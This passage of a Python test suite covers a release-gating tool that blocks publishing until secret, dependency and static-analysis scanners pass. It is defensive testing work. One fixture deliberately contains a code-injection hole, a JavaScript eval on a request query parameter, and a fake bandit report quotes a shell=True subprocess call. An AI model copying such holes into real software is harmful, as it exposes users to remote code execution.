        (self.run / "plan.json").write_text(json.dumps({"scanners": []}))
        (self.run / "triage.json").write_text(json.dumps(exclusions))
        second = workflow.run_directory(self.repo, "second")
        second.mkdir(parents=True)
        (second / "public-export.txt").write_text("".join(p + "\n" for p in listed))
        self.assert_status(self.cli("plan", run="second"), "PASS")
        self.assertEqual(workflow.read_json(second / "triage.json"), exclusions)
        self.assertNotIn("package.json", workflow.paths_for(self.repo, second, self.testbed.manifest))

    def test_exclusion_recorded_after_approval_blocks_publish(self):
        (self.repo / "notes.txt").write_text("Public notes\n")
        self.testbed.commit("Add public notes")
        attempt = self.export()
        self.assertIn("notes.txt", workflow.read_json(attempt / "allowlist.json"))
        self.prepare()
        self.push()
        triage = workflow.read_json(self.run / "triage.json")
        (self.run / "triage.json").write_text(json.dumps([*triage, {"decision": "exclude", "path": "notes.txt"}]))
        self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "allowlist-changed")
        self.assertFalse((self.run / "published.json").exists())

    def test_allowlist_diff_since_published_approval(self):
        self.export()
        self.prepare()
        self.push()
        self.assert_status(self.cli("publish", *self.target_flags()), "PASS")
        (self.repo / "new.txt").write_text("Public testbed")
        self.testbed.commit("Add public file")
        self.export(run="second")
        record = self.assert_status(self.cli("approve", *self.target_flags(), run="second"), "PASS")
        self.assertEqual(record["allowlist_diff"], {"added": ["new.txt"], "removed": []})

    def passing_scan(self, attempt, name, receipt, timeout, repo, **kwargs):
        return {"name": name, "outcome": "PASS", "version": "synthetic", "output_sha256": "a" * 64,
                **({"coverage": "covered"} if name == "osv-scanner" else {}),
                **({"coverage": "checked"} if name in workflow.APPSEC_SCANNERS else {}),
                "export_head": receipt["export_head"], "export_tree": receipt["export_tree"]}

    def test_default_coverage_blocks_approval_without_sast(self):
        (self.repo / "tests/app.js").write_text("export const read = req => eval(req.query.x);\n")
        self.testbed.commit("Add JavaScript fixture")

        def scan(attempt, name, receipt, timeout, repo, **kwargs):
            result = self.passing_scan(attempt, name, receipt, timeout, repo)
            if name == "opengrep":
                return {**result, "outcome": "INCOMPLETE", "reason": "scanner-missing", "version": None}
            return result

        with patch.object(workflow.shutil, "which", return_value=None), \
                patch.object(workflow, "scan_export", side_effect=scan), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan"), "PASS")
            exported = self.assert_status(self.cli("export", "--verify"), "INCOMPLETE")
        report = workflow.read_json(self.run / exported["report"])
        self.assertEqual(report.get("required_scanners"), ["bandit", "gitleaks", "opengrep", "trufflehog"])
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "coverage-required")
        self.assertFalse((self.run / "approval.json").exists())

    def test_owner_coverage_acceptance_binds_the_candidate_and_keeps_findings_blocking(self):
        (self.repo / "tests/app.js").write_text("const count = 1;\n")
        self.testbed.commit("Add JavaScript fixture")
        outcome = "INCOMPLETE"

        def scan(attempt, name, receipt, timeout, repo, **kwargs):
            result = self.passing_scan(attempt, name, receipt, timeout, repo)
            if name == "opengrep":
                return {**result, "outcome": outcome,
                        "reason": "scanner-missing" if outcome == "INCOMPLETE" else "scanner-findings"}
            return result

        with patch.object(workflow.shutil, "which", return_value=None), \
                patch.object(workflow, "scan_export", side_effect=scan), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan"), "PASS")
            self.assert_status(self.cli("export", "--verify"), "INCOMPLETE")
            tree = workflow.read_json(workflow.export_attempt(self.run) / "receipt.json")["export_tree"]
            policy = {"terms": ["HiddenPerson"], "coverage_acceptance": {"id": "risk_review", "export_tree": tree,
                      "gaps": {"opengrep": "scanner-missing"}}}
            self.testbed.denylist.write_text(json.dumps(policy))
            self.assert_status(self.cli("export", "--verify"), "INCOMPLETE", "denylist-not-reference")
            self.reference.write_text(rc.sha256(self.testbed.denylist.read_bytes()) + "\n")
            exported = self.assert_status(self.cli("export", "--verify"), "PASS")
            attempt = workflow.export_attempt(self.run)
            self.assertIn("Owner coverage acceptance risk_review: opengrep (scanner-missing)", (attempt / "report.md").read_text())
            self.assertIn({"name": "opengrep", "outcome": "INCOMPLETE"}, exported["scanners"])
            self.prepare()

            outcome = "FAIL"
            self.assert_status(self.cli("export", "--verify"), "FAIL", "scanner-not-pass")
            outcome = "INCOMPLETE"
            (self.repo / "tests/app.js").write_text("const count = 2;\n")
            self.testbed.commit("Change the candidate")
            self.assert_status(self.cli("export", "--verify"), "INCOMPLETE")

    def test_approval_requires_both_secret_scanners(self):
        attempt = self.export(("osv-scanner",))
        scans = attempt / "scanners.json"
        scans.write_text(json.dumps([r for r in workflow.read_json(scans) if r["name"] != "trufflehog"]))
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "coverage-required")
        self.assertFalse((self.run / "approval.json").exists())
        self.assertEqual(list(workflow.guard_records_root().glob("*/*")), [])
        self.export(("gitleaks",), run="second")
        approved = self.assert_status(self.cli("approve", *self.target_flags(), run="second"), "PASS")
        self.assertNotIn("scanner_waiver", approved)
        self.assertEqual([s["name"] for s in approved["scanners"]], ["bandit", "gitleaks", "trufflehog"])

    def test_an_edited_record_without_a_secret_scanner_does_not_publish(self):
        self.export()
        self.prepare()
        self.push()
        approval = self.run / "approval.json"
        record = workflow.read_json(approval)
        for scanners in ([], [{"name": "osv-scanner", "result_sha256": "a" * 64}]):
            approval.write_text(json.dumps({**record, "scanners": scanners}))
            self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE")
        approval.write_text(json.dumps({**record, "scanner_waiver": True}))
        self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "approval-invalid")
        self.assertFalse((self.run / "published.json").exists())

    def test_selected_missing_scanner_blocks_approval(self):
        self.assert_status(self.cli("plan", "--scanner", "gitleaks"), "PASS")
        with patch.object(rc, "verify", side_effect=verified), patch.object(workflow.shutil, "which", return_value=None):
            result = self.assert_status(self.cli("export", "--verify"), "INCOMPLETE")
        self.assertEqual(result["scanners"], [{"name": name, "outcome": "INCOMPLETE"}
                                              for name in ("bandit", "gitleaks", "trufflehog")])
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "coverage-required")

    def test_changed_recipe_blocks_approval(self):
        self.export()
        manifest = self.repo / "release-check.json"
        obj = json.loads(manifest.read_text())
        obj["exclude"] = ["unrelated-file"]
        manifest.write_text(json.dumps(obj))
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "recipe-changed")

    def test_historical_attribution_must_survive_allowlist(self):
        (self.repo / "NOTICE").write_text("Required upstream attribution")
        self.testbed.commit("Add attribution")
        self.testbed.git("rm", "NOTICE")
        self.testbed.git("commit", "-q", "-m", "Remove attribution")
        self.assert_status(self.cli("plan"), "PASS")
        with patch.object(rc, "verify", side_effect=verified):
            result = self.assert_status(self.cli("export", "--verify"), "FAIL")
        report = workflow.read_json(self.run / "attempts" / result["attempt"] / "report.json")
        self.assertIn("historical-attribution-missing", report["reasons"])
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "historical-attribution-missing")

    def test_adapter_scans_receipt_commit_and_discards_raw_findings(self):
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        (attempt / "export/README.md").write_text("Mutable working tree excluded from scanner input")
        binary = self.root / "gitleaks"
        script = """import json, pathlib, subprocess, sys
args = sys.argv[1:]
if args == ['version']:
    print('synthetic-scanner-version')
    sys.exit(0)
clone = pathlib.Path(args[1])
assert clone != pathlib.Path(EXPORT)
assert subprocess.check_output(['git', '-C', str(clone), 'rev-parse', 'HEAD']).decode().strip() == HEAD
assert 'Mutable working tree' not in (clone / 'README.md').read_text()
assert '--ignore-gitleaks-allow' in args
assert '--config' in args
report = pathlib.Path(args[args.index('--report-path') + 1])
report.write_text('[{"Secret":"testbed-only-sensitive-marker"}]')
sys.exit(1)
"""
        binary.write_text('#!' + sys.executable + '\n' + 'EXPORT = ' + repr(str(attempt / 'export')) + '\nHEAD = ' + repr(receipt['export_head']) + '\n' + script)
        binary.chmod(0o700)
        with patch.object(workflow.shutil, "which", return_value=str(binary)):
            result = workflow.scan_export(attempt, "gitleaks", receipt, 300, self.repo)
        self.assertEqual(result["outcome"], "FAIL")
        self.assertEqual(result["export_head"], receipt["export_head"])
        self.assertEqual(result["version"], "synthetic-scanner-version")
        self.assertNotIn("testbed-only-sensitive-marker", json.dumps(result))
        self.assertFalse(any(p.name.startswith("scanner-") for p in self.root.iterdir()))

    def test_trufflehog_requires_completion_and_rejects_error_or_findings(self):
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        binary = self.root / "trufflehog"
        for rows, code, expected in [
            ([{"msg": "started scanning"}], 0, "INCOMPLETE"),
            ([{"msg": "finished scanning"}, {"level": "error", "msg": "synthetic error"}], 0, "INCOMPLETE"),
            ([{"msg": "finished scanning"}], 2, "INCOMPLETE"),
            ([{"msg": "finished scanning"}], 0, "PASS"),
            ([{"msg": "finished scanning"}, {"DetectorName": "Synthetic", "Raw": "testbed-only-sensitive-marker"}], 183, "FAIL"),
        ]:
            with self.subTest(expected=expected, code=code, rows=rows):
                binary.write_text('#!' + sys.executable + '\nimport json, sys\n'
                                  'if sys.argv[1:] == ["--version"]:\n print("synthetic-version"); sys.exit(0)\n'
                                  'assert "--no-verification" in sys.argv and "--fail-on-scan-errors" in sys.argv\n'
                                  'assert "--no-ignore-tag" in sys.argv\n'
                                  'rows = ' + repr(rows) + '\n'
                                  'for row in rows: print(json.dumps(row))\n'
                                  'sys.exit(' + str(code) + ')\n')
                binary.chmod(0o700)
                with patch.object(workflow.shutil, "which", return_value=str(binary)):
                    result = workflow.scan_export(attempt, "trufflehog", receipt, 300, self.repo)
                self.assertEqual(result["outcome"], expected)
                self.assertNotIn("testbed-only-sensitive-marker", json.dumps(result))

    def test_scanner_timeout_is_incomplete(self):
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        binary = self.root / "gitleaks"
        binary.write_text('#!' + sys.executable + '\nimport sys, time\n'
                          'if sys.argv[1:] == ["version"]: print("synthetic-version"); sys.exit(0)\n'
                          'time.sleep(10)\n')
        binary.chmod(0o700)
        with patch.object(workflow.shutil, "which", return_value=str(binary)):
            result = workflow.scan_export(attempt, "gitleaks", receipt, 1, self.repo)
        self.assertEqual(result["outcome"], "INCOMPLETE")

    def fake_trufflehog(self, body):
        binary = self.root / "trufflehog"
        binary.write_text('#!' + sys.executable + '\nimport json, sys, time\n'
                          'if sys.argv[1:] == ["--version"]:\n print("synthetic-version"); sys.exit(0)\n' + body)
        binary.chmod(0o700)
        return binary

    def test_plan_rejects_trufflehog_without_required_flags(self):
        old_help = "".join("      --[no-]" + flag + "\n" for flag in
                           ("json", "no-verification", "no-verification-cache", "no-color", "no-update", "fail", "fail-on-scan-errors"))
        old_help += "      --branch=BRANCH\n      --[no-]no-ignore-tags-cache\n"
        binary = self.fake_trufflehog("print(" + repr(old_help) + ")\n")
        with patch.object(workflow.shutil, "which", return_value=str(binary)):
            result = self.assert_status(self.cli("plan", "--scanner", "trufflehog"), "INCOMPLETE", "scanner-unsupported")
            self.assertEqual(result.get("detail"), "trufflehog lacks --no-ignore-tag")
            self.assertFalse((self.run / "plan.json").exists())
            self.fake_trufflehog("print(" + repr(old_help + "      --[no-]no-ignore-tag\n") + ")\n")
            self.assert_status(self.cli("plan", "--scanner", "trufflehog"), "PASS")

    def test_scanner_results_record_why_they_are_not_pass(self):
        stderr = io.StringIO()
        with patch.object(workflow.shutil, "which", return_value=None):
            self.assert_status(self.cli("plan", "--scanner", "gitleaks", "--scanner", "trufflehog"), "PASS")
            with patch.object(rc, "verify", side_effect=verified), redirect_stderr(stderr):
                exported = self.assert_status(self.cli("export", "--verify"), "INCOMPLETE")
        attempt = self.run / "attempts" / exported["attempt"]
        results = workflow.read_json(attempt / "scanners.json")
        self.assertEqual([(r["name"], r["outcome"], r.get("reason")) for r in results],
                         [(name, "INCOMPLETE", "scanner-missing") for name in ("bandit", "gitleaks", "trufflehog")])
        self.assertIn("scanner: trufflehog INCOMPLETE (scanner-missing)", stderr.getvalue())
        with redirect_stderr(io.StringIO()):
            refused = self.cli("approve", *self.target_flags())
        self.assert_status(refused, "INCOMPLETE", "coverage-required")
        self.assertFalse((self.run / "approval.json").exists())
        receipt = workflow.read_json(attempt / "receipt.json")
        finished = 'print(json.dumps({"msg": "finished scanning"}))\n'
        for body, timeout, expected in [
            ('print("trufflehog: error: unknown long flag --no-ignore-tag"); sys.exit(1)\n', 300, ("INCOMPLETE", "scanner-exit-code")),
            ("time.sleep(10)\n", 1, ("INCOMPLETE", "scanner-timeout")),
            (finished + 'print(json.dumps({"DetectorName": "Synthetic"})); sys.exit(183)\n', 300, ("FAIL", "scanner-findings")),
            (finished, 300, ("PASS", None)),
        ]:
            with self.subTest(expected=expected):
                binary = self.fake_trufflehog(body)
                with patch.object(workflow.shutil, "which", return_value=str(binary)):
                    result = workflow.scan_export(attempt, "trufflehog", receipt, timeout, self.repo)
                self.assertEqual((result["outcome"], result.get("reason")), expected)

    def fake_osv(self, body):
        binary = self.root / "osv-scanner"
        binary.write_text('#!' + sys.executable + '\nimport json, pathlib, sys\nargs = sys.argv[1:]\n'
                          'if args == ["--version"]:\n print("osv-scanner version: 9.9.9\\ncommit: synthetic"); sys.exit(0)\n'
                          'if args == ["scan", "source", "--help"]:\n'
                          ' print("--recursive --no-ignore --allow-no-lockfiles --all-packages --config --format --output-file"); sys.exit(0)\n'
                          'assert args[:2] == ["scan", "source"] and "--allow-no-lockfiles" in args\n'
                          'assert pathlib.Path(args[args.index("--config") + 1]).read_text() == ""\n'
                          'output, clone = pathlib.Path(args[args.index("--output-file") + 1]), args[-1]\n' + body)
        binary.chmod(0o700)
        return binary

    def osv_report(self, max_severity="8.6", label="HIGH", events=({"introduced": "0"}, {"fixed": "2.10.1"})):
        vulnerability = {"id": OSV_ADVISORY["id"], "aliases": OSV_ADVISORY["aliases"],
                         "database_specific": {"severity": label},
                         "affected": [{"package": {"ecosystem": "PyPI", "name": "jinja2"},
                                       "ranges": [{"type": "ECOSYSTEM", "events": list(events)}]}]}
        return {"results": [{"source": {"path": "CLONE/requirements.txt", "type": "lockfile"}, "packages": [{
            "package": {"name": "jinja2", "version": "2.10", "ecosystem": "PyPI"},
            "groups": [{"ids": [OSV_ADVISORY["id"]], "aliases": OSV_ADVISORY["aliases"], "max_severity": max_severity}],
            "vulnerabilities": [vulnerability]}]}]}

    def osv_body(self, report, code):
        return ('output.write_text(' + repr(json.dumps(report)) + '.replace("CLONE", clone))\n'
                'sys.exit(' + str(code) + ')\n')

    def test_osv_coverage_and_critical_advisories_gate_approval(self):
        self.enterContext(self.fake_scanners())
        critical = self.osv_report(max_severity="9.8", label="", events=({"introduced": "0"},))
        clean = {"results": [{"source": {"path": "CLONE/uv.lock"}, "packages": [
            {"package": {"name": "jinja2", "version": "2.10", "ecosystem": "PyPI"}}]}]}
        partial = {"results": [{**clean["results"][0], "packages": [
            {**clean["results"][0]["packages"][0], "vulnerabilities": []}]}]}
        for run, filename, report, code, outcome, coverage in (
            ("critical", "requirements.txt", critical, 1, "FAIL", "covered"),
            ("clean", "requirements.txt", clean, 0, "PASS", "covered"),
            ("partial", "requirements.txt", partial, 0, "INCOMPLETE", None),
            ("unsupported", "requirements.custom", {"results": []}, 0, "INCOMPLETE", "uncovered"),
        ):
            with self.subTest(run=run):
                (self.repo / filename).write_text(f"jinja2==2.10\n# {run}\n")
                if run == "clean":
                    (self.repo / "uv.lock").write_text("version = 1\n")
                self.testbed.commit("Set dependency inventory")
                binary = self.fake_osv(self.osv_body(report, code))
                stderr = io.StringIO()
                with patch.dict(os.environ, {"PATH": str(binary.parent) + os.pathsep + os.environ["PATH"]}), \
                        patch.object(rc, "verify", side_effect=verified), redirect_stderr(stderr):
                    self.assert_status(self.cli("plan", "--scanner", "gitleaks", "--scanner", "osv-scanner", run=run), "PASS")
                    exported = self.cli("export", "--verify", run=run)
                    attempt = exported[1]["attempt"]
                    directory = workflow.run_directory(self.repo, run)
                    results_path = directory / "attempts" / attempt / "scanners.json"
                    results = workflow.read_json(results_path)
                    osv = next(r for r in results if r["name"] == "osv-scanner")
                    if run == "clean":
                        legacy = {key: value for key, value in osv.items() if key != "coverage"}
                        results_path.write_text(json.dumps([legacy if r == osv else r for r in results]))
                        self.assert_status(self.cli("approve", *self.target_flags(), run=run), "INCOMPLETE", "coverage-required")
                        results_path.write_text(json.dumps(results))
                    approval = self.cli("approve", *self.target_flags(), run=run)
                self.assert_status(approval, "PASS" if outcome == "PASS" else "INCOMPLETE",
                                   None if outcome == "PASS" else "scanner-not-pass" if outcome == "FAIL" else "coverage-required")
                self.assertEqual((directory / "approval.json").exists(), outcome == "PASS")
                self.assert_status(exported, outcome)
                self.assertEqual(osv.get("coverage"), coverage)
                if run == "partial":
                    self.assertEqual(osv["reason"], "scanner-report")
                if coverage == "uncovered":
                    self.assertIn("Manual dependency review required", stderr.getvalue())
                (self.repo / filename).unlink()

    def test_osv_scanner_blocks_only_fixable_critical_or_high_advisories(self):
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        unfixed = ({"introduced": "0"},)
        for report, code, expected in [
            (self.osv_report(), 1, ("FAIL", "scanner-findings", True)),
            (self.osv_report(max_severity="9.8", label=""), 1, ("FAIL", "scanner-findings", True)),
            (self.osv_report(max_severity="", label="CRITICAL", events=unfixed), 1, ("FAIL", "scanner-findings", True)),
            (self.osv_report(events=unfixed), 1, ("FAIL", "scanner-findings", True)),
            (self.osv_report(max_severity="5.3", label="MODERATE"), 1, ("PASS", None, False)),
            ({"results": []}, 0, ("INCOMPLETE", "scanner-coverage-review-required", None)),
            ({"results": []}, 1, ("INCOMPLETE", "scanner-exit-code", None)),
            ({"results": [{"source": {"path": "/elsewhere/requirements.txt"}, "packages": []}]}, 0, ("INCOMPLETE", "scanner-report", None)),
            ({"results": "invalid"}, 0, ("INCOMPLETE", "scanner-report", None)),
            ({"results": [{**self.osv_report()["results"][0], "packages": [{**self.osv_report()["results"][0]["packages"][0], "groups": []}]}]},
             1, ("INCOMPLETE", "scanner-report", None)),
        ]:
            with self.subTest(expected=expected, report=report):
                binary = self.fake_osv(self.osv_body(report, code))
                with patch.object(workflow.shutil, "which", return_value=str(binary)):
                    result = workflow.scan_export(attempt, "osv-scanner", receipt, 300, self.repo)
                self.assertEqual((result["outcome"], result.get("reason")), expected[:2])
                self.assertEqual(result["version"], "osv-scanner version: 9.9.9")
                if expected[2] is not None:
                    [advisory] = result["advisories"]
                    self.assertEqual((advisory["ids"], advisory["package"], advisory["version"], advisory["path"], advisory["blocking"]),
                                     ([OSV_ADVISORY["id"]], "jinja2", "2.10", "requirements.txt", expected[2]))

    def test_osv_owner_acceptance_clears_only_exact_high_advisories_without_a_fix(self):
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        unfixed = ({"introduced": "0"},)
        accepted = frozenset({OSV_ADVISORY["id"]})
        two_ids = self.osv_report(events=unfixed)
        row = two_ids["results"][0]["packages"][0]
        row["groups"][0]["ids"].append("PYSEC-2000-1")
        row["vulnerabilities"].append({**row["vulnerabilities"][0], "id": "PYSEC-2000-1"})
        for report, ids, expected in [
            (self.osv_report(events=unfixed), accepted, ("PASS", False)),
            (self.osv_report(events=unfixed), frozenset({"GHSA-0000-0000-0000"}), ("FAIL", True)),
            (self.osv_report(max_severity="9.8", label="", events=unfixed), accepted, ("FAIL", True)),
            (self.osv_report(max_severity="", label="CRITICAL", events=unfixed), accepted, ("FAIL", True)),
            (self.osv_report(), accepted, ("FAIL", True)),
            (two_ids, accepted, ("FAIL", True)),
        ]:
            with self.subTest(report=report, ids=ids):
                binary = self.fake_osv(self.osv_body(report, 1))
                with patch.object(workflow.shutil, "which", return_value=str(binary)):
                    result = workflow.scan_export(attempt, "osv-scanner", receipt, 300, self.repo, accepted_advisories=ids)
                [advisory] = result["advisories"]
                self.assertEqual((result["outcome"], advisory["blocking"]), expected)
                self.assertEqual(advisory.get("owner_accepted", False), not expected[1])

    def test_high_advisory_without_fix_needs_trusted_exact_tree_acceptance(self):
        self.enterContext(self.fake_scanners())
        (self.repo / "uv.lock").write_text("version = 1\n")
        self.testbed.commit("Add a dependency with a high advisory and no fix")
        report = self.osv_report(events=({"introduced": "0"},))
        report["results"][0]["source"]["path"] = "CLONE/uv.lock"
        binary = self.fake_osv(self.osv_body(report, 1))

        def export(*expected):
            with patch.dict(os.environ, {"PATH": str(binary.parent) + os.pathsep + os.environ["PATH"]}), \
                    patch.object(rc, "verify", side_effect=verified), redirect_stderr(io.StringIO()):
                return self.assert_status(self.cli("export", "--verify"), *expected)

        def accept(tree, advisories=(OSV_ADVISORY["id"],), trusted=True):
            self.testbed.denylist.write_text(json.dumps({"terms": ["HiddenPerson"], "advisory_acceptance": {
                "export_tree": tree, "advisories": list(advisories)}}))
            if trusted:
                self.reference.write_text(rc.sha256(self.testbed.denylist.read_bytes()) + "\n")

        self.assert_status(self.cli("plan", "--scanner", "gitleaks", "--scanner", "osv-scanner"), "PASS")
        export("FAIL", "scanner-not-pass")
        tree = workflow.read_json(workflow.export_attempt(self.run) / "receipt.json")["export_tree"]
        accept("0" * 40)
        export("FAIL", "scanner-not-pass")
        accept(tree, ("GHSA-0000-0000-0000",))
        export("FAIL", "scanner-not-pass")
        accept(tree, trusted=False)
        export("INCOMPLETE", "denylist-not-reference")
        accept(tree, ())
        export("INCOMPLETE", "advisory-acceptance-invalid")
        real_acceptance = workflow.owner_advisory_acceptance

        def revoke_during_scan(*args):
            accepted = real_acceptance(*args)
            accept("0" * 40)
            return accepted

        accept(tree)
        with patch.object(workflow, "owner_advisory_acceptance", side_effect=revoke_during_scan):
            export("INCOMPLETE", "denylist-changed")
        accept(tree)
        export("PASS")
        [advisory] = next(r for r in workflow.read_json(workflow.export_attempt(self.run) / "scanners.json")
                          if r["name"] == "osv-scanner")["advisories"]
        self.assertEqual((advisory["blocking"], advisory["owner_accepted"]), (False, True))
        accepted = self.testbed.denylist.read_bytes()
        accept("0" * 40)
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "advisory-acceptance-stale")
        self.testbed.denylist.write_bytes(accepted)
        self.reference.write_text(rc.sha256(accepted) + "\n")

        def revoke_during_approve(target):
            accept("0" * 40)
            return True

        with patch.object(workflow, "owner_allows_public", side_effect=revoke_during_approve):
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "denylist-changed")
        self.assertFalse((self.run / "approval.json").exists())
        self.testbed.denylist.write_bytes(accepted)
        self.reference.write_text(rc.sha256(accepted) + "\n")
        self.assert_status(self.cli("approve", *self.target_flags()), "PASS")

    def test_osv_scanner_missing_tool_or_database_is_incomplete(self):
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        old = self.fake_osv(self.osv_body({"results": []}, 0)).read_text().replace("9.9.9", "2.5.0")
        (self.root / "osv-scanner").write_text(old)
        with patch.object(workflow.shutil, "which", return_value=str(self.root / "osv-scanner")):
            self.assertEqual(workflow.scan_export(attempt, "osv-scanner", receipt, 300, self.repo)["reason"], "scanner-version")
        with patch.object(workflow.shutil, "which", return_value=None):
            self.assertEqual(workflow.scan_export(attempt, "osv-scanner", receipt, 300, self.repo)["reason"], "scanner-missing")
        offline = self.fake_osv('import os\nassert "--offline-vulnerabilities" in args\n'
                                'assert os.path.isabs(os.environ["OSV_SCANNER_LOCAL_DB_CACHE_DIRECTORY"])\n'
                                'print("could not load db for PyPI ecosystem: unable to fetch OSV database: '
                                'no offline version of the OSV database is available"); sys.exit(127)\n')
        for database in (self.root / "absent-db", self.root, Path(os.path.relpath(self.root))):
            with self.subTest(database=database), patch.object(workflow.shutil, "which", return_value=str(offline)), \
                    patch.dict(os.environ, {"COLDRELEASE_OSV_DB": str(database)}):
                result = workflow.scan_export(attempt, "osv-scanner", receipt, 300, self.repo)
            self.assertEqual((result["outcome"], result["reason"], result["database"]),
                             ("INCOMPLETE", "scanner-database-missing", "offline"))

    @unittest.skipUnless(shutil.which("osv-scanner"), "osv-scanner is not installed")
    def test_real_osv_scanner_offline_database_blocks_pinned_vulnerable_package(self):
        self.enterContext(self.fake_scanners())
        database = self.root / "osv-db"
        (database / "osv-scalibr/PyPI").mkdir(parents=True)
        with zipfile.ZipFile(database / "osv-scalibr/PyPI/all.zip", "w") as archive:
            archive.writestr(OSV_ADVISORY["id"] + ".json", json.dumps(OSV_ADVISORY))
        requirements = self.repo / "requirements.txt"
        requirements.write_text("jinja2==2.10\n")
        (self.repo / "osv-scanner.toml").write_text('[[IgnoredVulns]]\nid = "' + OSV_ADVISORY["id"] + '"\n'
                                                    '[[PackageOverrides]]\nname = "jinja2"\necosystem = "PyPI"\nignore = true\n')
        self.testbed.commit("Pin a package with a known advisory")
        stderr = io.StringIO()
        with patch.dict(os.environ, {"COLDRELEASE_OSV_DB": str(database)}):
            self.assert_status(self.cli("plan", "--scanner", "osv-scanner"), "PASS")
            with patch.object(rc, "verify", side_effect=verified), redirect_stderr(stderr):
                exported = self.assert_status(self.cli("export", "--verify"), "FAIL")
        self.assertEqual(exported["scanners"], [{"name": "bandit", "outcome": "PASS"},
                                                {"name": "gitleaks", "outcome": "PASS"},
                                                {"name": "osv-scanner", "outcome": "FAIL"},
                                                {"name": "trufflehog", "outcome": "PASS"}])
        result = next(r for r in workflow.read_json(self.run / "attempts" / exported["attempt"] / "scanners.json")
                      if r["name"] == "osv-scanner")
        self.assertEqual((result["database"], [a["ids"] for a in result["advisories"] if a["blocking"]]),
                         ("offline", [[OSV_ADVISORY["id"]]]))
        self.assertIn(OSV_ADVISORY["id"], stderr.getvalue())
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "scanner-not-pass")
        requirements.write_text("jinja2==2.10.1\n")
        self.testbed.commit("Pin the fixed version")
        self.enterContext(patch.dict(os.environ, {"COLDRELEASE_OSV_DB": str(database)}))
        self.assert_status(self.cli("plan", run="clean"), "PASS")
        with patch.object(rc, "verify", side_effect=verified):
            clean_export = self.assert_status(self.cli("export", "--verify", run="clean"), "INCOMPLETE")
        clean_run = workflow.run_directory(self.repo, "clean")
        clean_report = workflow.read_json(clean_run / clean_export["report"])
        self.assertEqual(clean_report["manifests_without_lockfiles"], ["requirements.txt"])
        clean = next(r for r in clean_report["scanners"] if r["name"] == "osv-scanner")
        self.assertEqual((clean["coverage"], clean["reason"]), ("incomplete", "dependency-lock-missing"))
        (self.repo / "uv.lock").write_text('version = 1\nrequires-python = ">=3.10"\n\n[[package]]\n'
                                          'name = "jinja2"\nversion = "2.10.1"\n'
                                          'source = {registry = "https://pypi.org/simple"}\n')
        self.testbed.commit("Lock the fixed dependency")
        locked = self.export(("osv-scanner",), run="locked", fake=False)
        scan = next(r for r in workflow.read_json(locked / "scanners.json") if r["name"] == "osv-scanner")
        self.assertEqual((scan["coverage"], scan["advisories"]), ("covered", []))

    def fake_bandit(self, report, code, version="1.9.4", *, binary=None):
        binary = binary or self.root / "bandit"
        binary.write_text('#!' + sys.executable + '\nimport json, pathlib, sys\nargs = sys.argv[1:]\n'
                          'if args == ["--version"]:\n print("bandit ' + version + '\\n  python version = 3"); sys.exit(0)\n'
                          'if args == ["--help"]:\n print("--recursive --ini --ignore-nosec --quiet --format --output"); sys.exit(0)\n'
                          'assert "--ignore-nosec" in args and "--recursive" in args\n'
                          'assert pathlib.Path(args[args.index("--ini") + 1]).read_text() == "[bandit]\\n"\n'
                          'output, clone = pathlib.Path(args[args.index("--output") + 1]), args[-1]\n'
                          'raw = ' + repr(report if isinstance(report, str) else json.dumps(report)) + '.replace("CLONE", clone)\n'
                          'try:\n'
                          ' data = json.loads(raw)\n'
                          ' data.setdefault("metrics", {"_totals": {}, **{str(p): {} for p in pathlib.Path(clone).rglob("*.py")}})\n'
                          ' raw = json.dumps(data)\n'
                          'except ValueError: pass\n'
                          'output.write_text(raw)\n'
                          'sys.exit(' + str(code) + ')\n')
        binary.chmod(0o700)
        return binary

    def bandit_report(self, **overrides):
        row = {"filename": "CLONE/app.py", "test_id": "B602", "test_name": "subprocess_popen_with_shell_equals_true",
               "line_number": 8, "issue_severity": "HIGH", "issue_confidence": "HIGH", "code": "subprocess.run(command, shell=True)"}
        return {"errors": [], "results": [{**row, **overrides}]}

    def which_bandit(self, binary):
        real = shutil.which
        return patch.object(workflow.shutil, "which", side_effect=lambda name, *a, **k: str(binary) if name == "bandit" else real(name, *a, **k))

    def test_high_risk_bandit_blocks_approval_until_exact_review(self):
        app = self.repo / "app.py"
        app.write_text("print('synthetic fixture')\n" * 8)
        self.testbed.commit("Add Bandit fixture")
        bandit = self.fake_bandit(self.bandit_report(), 1)
        with self.fake_scanners(), self.which_bandit(bandit), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan", "--scanner", "bandit", "--scanner", "gitleaks"), "PASS")
            initial = self.cli("export", "--verify")
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "bandit-b602")
            self.assertFalse((self.run / "approval.json").exists())
            self.assertFalse((self.run / "release.git").exists())
            self.assertEqual(initial[1]["outstanding_findings"], 1)
            self.assert_status(initial, "FAIL")

            reviewed = self.assert_status(self.review("a\nVerified synthetic false positive.\n")[:2], "PASS")
            self.assertEqual(reviewed["decisions"], {"approve": 1})
            self.assert_status(self.cli("export", "--verify"), "PASS")

            self.fake_bandit(self.bandit_report(code="changed reported expression"), 1)
            self.assert_status(self.cli("export", "--verify"), "FAIL")
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "bandit-b602")

            self.fake_bandit(self.bandit_report(), 1)
            self.assert_status(self.cli("export", "--verify"), "PASS")
            app.write_text(app.read_text() + "\n")
            self.testbed.commit("Change Bandit fixture bytes")
